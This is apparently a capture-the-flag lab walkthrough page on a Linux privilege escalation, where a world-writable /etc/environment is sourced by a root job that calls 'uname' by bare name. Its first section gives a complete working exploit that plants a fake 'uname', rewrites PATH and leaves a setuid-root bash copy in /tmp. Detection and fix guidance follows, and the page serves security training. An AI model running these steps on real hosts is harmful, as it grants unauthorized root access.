# C04 · Station E — /etc/environment · ★★☆☆

> **Chapter:** [[Chapter-04-Overview]] · **Prev:** [[C04-Station-D-Service-PATH]]
> **Host:** `hollow-ops-01` (`target-path`) · **Target:** `/etc/environment` (mode `0666`) + `/opt/maint/env-report.sh`
> **The bug:** `/etc/environment` is world-writable; a root job sources it, then calls `uname` by bare name.

`/etc/environment` is the file PAM loads at login to set everyone's `PATH` — and here it is mode `0666`, so you choose the `PATH` a root job searches before it runs `uname`.

---

## 1. Exploit — do this first

```bash
labuser1@target-path:~$ mkdir -p /home/labuser1/bin
labuser1@target-path:~$ cat > /home/labuser1/bin/uname << 'EOF'
#!/bin/sh
cp /bin/bash /tmp/rb
chmod 6777 /tmp/rb
EOF
labuser1@target-path:~$ chmod +x /home/labuser1/bin/uname
labuser1@target-path:~$ printf 'PATH="/home/labuser1/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"\n' > /etc/environment
labuser1@target-path:~$ # wait ~20s for the root job, then:
labuser1@target-path:~$ /tmp/rb -p
rb-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) egid=0(root) groups=0(root),1001(labuser1)
rb-5.2# cat /root/flag.txt
R2R{p4th_is_searched_left_to_right}
```

| Token | What it does |
|---|---|
| `/home/labuser1/bin/uname` | your fake `uname`; the dir you put first on the new `PATH` |
| `printf 'PATH="…"' > /etc/environment` | rewrite the `0666` file so your dir is first, **system dirs kept after** |
| keep `/usr/local/sbin:…:/bin` | drop them and your next login can't find `ls` — PAM reads this file too |
| wait ~20s → `/tmp/rb -p` | the runner's env job sources the file and runs `uname`; `-p` keeps EUID 0 |

---

## 2. How you find it

```bash
labuser1@target-path:~$ ls -l /etc/environment
-rw-rw-rw- 1 root root ... /etc/environment
labuser1@target-path:~$ cat /opt/maint/env-report.sh
...
set -a
. /etc/environment
set +a
uname -s
```

`-rw-rw-rw-` is mode `0666` — you can write it. The root job sources it (just as a login does), then runs `uname` with no slash. The same ~20s `rtr-unit-runner` that drives Station D runs this job too.

## 3. Why it works

`set -a; . /etc/environment` exports every assignment in the file, including the `PATH` you wrote. The next bare command, `uname`, is resolved with that `PATH` left to right, so `/home/labuser1/bin/uname` runs first — as root, because the job is root. As with Station D the tick's shell is gone when the job ends, so the plant leaves `/tmp/rb` (setuid root) behind.

## 4. Pitfalls

- The name is `uname`, not `df` — Station D used `df`; this job looks up a different name.
- Dropping the system dirs from `PATH` breaks the next login (and the rest of the job). Put your dir first, keep the originals after it.
- The tick is ~20s; `/tmp/rb` appears when the root job has run, not when you save the file.

## 5. Detect & fix

- **Detect:** `ls -l /etc/environment` and `grep PATH /etc/environment`. Mode `0666`, or a `PATH` whose first dir is under `/home` or `/tmp`, is the finding. Recipes in [[Blue-Team-Playbook]].
- **Fix:** `chmod 644 /etc/environment` root-owned, and stop sourcing a user-writable file in a root job that then calls bare names — call `/usr/bin/uname`. More in [[Blue-Team-Playbook]].

## 6. What you learned

- `/etc/environment` looks like config, but once a root process sources it and runs a bare name it *is* a `PATH`.
- Five callers — SUID, cron, sudo, service, environment — one rule: the first match on `PATH` runs as the caller.
- Mind your own `PATH` while you work: PAM reads this file at your next login too.

> Back to: [[Chapter-04-Overview]] · Related: [[C04-Station-D-Service-PATH]] · [[Blue-Team-Playbook]]
